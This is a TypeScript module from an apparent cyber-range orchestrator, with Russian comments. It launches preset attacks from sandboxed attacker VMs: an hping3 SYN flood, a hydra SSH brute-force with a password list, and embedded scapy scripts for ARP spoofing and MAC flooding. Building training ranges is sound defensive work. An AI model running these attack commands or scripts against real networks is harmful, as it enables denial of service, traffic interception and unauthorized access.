// packages/orchestrator/src/attacks.ts
import { readFileSync } from "node:fs";
import { join } from "node:path";
import type { AttackId, AttackPreset, NodeId, OrchestratorEvent } from "@net-sim/contracts";
import { ConsoleBridge, runConsoleCommand } from "./console";

// Библиотека атак (cyber-range): запуск preset-атаки в консоли attacker-ноды.
// ИЗОЛЯЦИЯ (обязательно): attacker-ноды создаются без NAT (см. vm.ts, "-nic none"),
// атаки выполняются только по socket-линкам внутри песочницы.
//
// Реализовано в этом спринте: arp-spoof, mac-flood, syn-flood, brute-force.
// Остальные пресеты (dhcp-starvation, dns-spoof, mitm, vlan-hopping) объявлены
// в scenarios/attack-presets.json и вернут понятную ошибку до следующего спринта.

interface RunningAttack {
  attackId: string;
  attackerNodeId: NodeId;
  targetNodeId: NodeId;
  pid: string | null;
  timer: ReturnType<typeof setTimeout> | null;
}

export class AttackManager {
  private running = new Map<string, RunningAttack>(); // key: targetNodeId
  private presets = new Map<string, AttackPreset>();

  constructor(
    private consoles: Map<NodeId, ConsoleBridge>,
    private emit: (ev: OrchestratorEvent) => void,
    presetsPath: string,
  ) {
    const raw = JSON.parse(readFileSync(presetsPath, "utf8")) as AttackPreset[];
    for (const p of raw) this.presets.set(p.id, p);
  }

  listPresets(): AttackPreset[] {
    return [...this.presets.values()];
  }

  /** Какая атака последней била по узлу (для diagnostic attack-success/defense-active). */
  lastAttackOn(targetNodeId: NodeId): { attackId: string; attackerNodeId: NodeId } | null {
    const r = this.running.get(targetNodeId);
    return r ? { attackId: r.attackId, attackerNodeId: r.attackerNodeId } : null;
  }

  async run(attackId: string, attackerNodeId: NodeId, targetNodeId: NodeId): Promise<{ detail: string }> {
    const attacker = this.consoles.get(attackerNodeId);
    const target = this.consoles.get(targetNodeId);
    if (!attacker) throw new Error(`нет консоли attacker-ноды ${attackerNodeId} (VM запущена?)`);
    if (!target) throw new Error(`нет консоли цели ${targetNodeId} (VM запущена?)`);
    const preset = this.presets.get(attackId);
    if (!preset) throw new Error(`неизвестная атака: ${attackId}`);

    this.progress(attackId, "resolving-target", `определяю IP цели ${targetNodeId}`);
    const targetIp = await firstIpv4(target);
    if (!targetIp) throw new Error(`у цели ${targetNodeId} нет IPv4-адреса (задан ли startup-config?)`);

    let pid: string | null = null;
    switch (attackId as AttackId) {
      case "syn-flood": {
        this.progress(attackId, "starting", `hping3 SYN flood -> ${targetIp}:8080`);
        const out = await runConsoleCommand(
          attacker,
          `nohup hping3 -S --flood -p 8080 ${targetIp} >/tmp/ns-attack.log 2>&1 & echo PID=$!`,
        );
        pid = /PID=(\d+)/.exec(out)?.[1] ?? null;
        break;
      }
      case "arp-spoof": {
        this.progress(attackId, "starting", `scapy gratuitous ARP -> ${targetIp}`);
        const script = ARP_SPOOF_PY;
        const b64 = Buffer.from(script, "utf8").toString("base64");
        const out = await runConsoleCommand(
          attacker,
          `echo ${b64} | base64 -d > /tmp/ns-arp.py && nohup python3 /tmp/ns-arp.py ${targetIp} >/tmp/ns-attack.log 2>&1 & echo PID=$!`,
          15000,
        );
        pid = /PID=(\d+)/.exec(out)?.[1] ?? null;
        break;
      }
      case "mac-flood": {
        this.progress(attackId, "starting", "scapy random-src-MAC flood");
        const b64 = Buffer.from(MAC_FLOOD_PY, "utf8").toString("base64");
        const out = await runConsoleCommand(
          attacker,
          `echo ${b64} | base64 -d > /tmp/ns-macflood.py && nohup python3 /tmp/ns-macflood.py >/tmp/ns-attack.log 2>&1 & echo PID=$!`,
          15000,
        );
        pid = /PID=(\d+)/.exec(out)?.[1] ?? null;
        break;
      }
      case "brute-force": {
        this.progress(attackId, "starting", `hydra ssh brute-force -> ${targetIp}`);
        const words = ["root", "password", "123456", "admin", "frr", "host", "attack", "vyos", "kali", "letmein"];
        const wl = words.join("\\n");
        const out = await runConsoleCommand(
          attacker,
          `printf '${wl}\\n' > /tmp/ns-words.txt && nohup hydra -l root -P /tmp/ns-words.txt -t 4 -f ssh://${targetIp} >/tmp/ns-attack.log 2>&1 & echo PID=$!`,
          15000,
        );
        pid = /PID=(\d+)/.exec(out)?.[1] ?? null;
        break;
      }
      default:
        throw new Error(
          `пресет "${attackId}" объявлен в библиотеке, но его реализация — следующий спринт (MVP: arp-spoof, mac-flood, syn-flood, brute-force)`,
        );
    }

    // Авто-стоп по estimatedSec пресета: атака не живёт дольше заявленного.
    const timer = setTimeout(() => {
      void this.stopByTarget(targetNodeId);
    }, preset.estimatedSec * 1000);
    timer.unref?.();

    this.running.set(targetNodeId, { attackId, attackerNodeId, targetNodeId, pid, timer });
    this.progress(attackId, "running", `атака запущена (pid=${pid ?? "?"}), авто-стоп через ${preset.estimatedSec}с`);
    return { detail: `attack ${attackId} running, target ${targetIp}` };
  }

  async stopByTarget(targetNodeId: NodeId): Promise<void> {
    const r = this.running.get(targetNodeId);
    if (!r) return;
    if (r.timer) clearTimeout(r.timer);
    const attacker = this.consoles.get(r.attackerNodeId);
    if (attacker && r.pid) {
      await runConsoleCommand(attacker, `kill ${r.pid} 2>/dev/null; true`, 3000);
    }
    this.running.delete(targetNodeId);
    this.progress(r.attackId, "stopped", `атака по узлу ${targetNodeId} остановлена`);
  }

  private progress(attackId: string, stage: string, detail: string): void {
    this.emit({ type: "attack.progress", attackId, stage, detail });
  }
}

/** Первый глобальный IPv4 узла через его консоль. */
export async function firstIpv4(console: ConsoleBridge): Promise<string | null> {
  const out = await runConsoleCommand(console, "ip -4 -o addr show scope global", 6000);
  const m = /inet\s+(\d+\.\d+\.\d+\.\d+)\//.exec(out);
  return m?.[1] ?? null;
}

/** MAC первого интерфейса eth0 узла через консоль. */
export async function macOf(console: ConsoleBridge): Promise<string | null> {
  const out = await runConsoleCommand(console, "cat /sys/class/net/eth0/address", 5000);
  const m = /([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}/.exec(out);
  return m?.[0]?.toLowerCase() ?? null;
}

// scapy: жертве шлются gratuitous ARP reply «все хосты /24 — это MAC атакера».
const ARP_SPOOF_PY = `import sys, time
from scapy.all import Ether, ARP, sendp, get_if_hwaddr

victim = sys.argv[1]
me = get_if_hwaddr("eth0")
subnet = victim.rsplit(".", 1)[0]
pkts = []
for i in range(1, 255):
    ip = "%s.%d" % (subnet, i)
    if ip == victim:
        continue
    pkts.append(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=ip, pdst=victim, hwsrc=me))
while True:
    for p in pkts:
        sendp(p, iface="eth0", verbose=0)
    time.sleep(2)
`;

// scapy: шторм кадров со случайными source MAC (переполнение CAM-таблицы).
const MAC_FLOOD_PY = `from scapy.all import Ether, ARP, sendp, RandMAC
import time

while True:
    pkt = Ether(src=RandMAC(), dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, psrc="10.0.0.99", pdst="10.0.0.1")
    sendp(pkt, iface="eth0", verbose=0)
    time.sleep(0.01)
`;

export const ATTACK_PRESETS_PATH_DEFAULT = join("scenarios", "attack-presets.json");
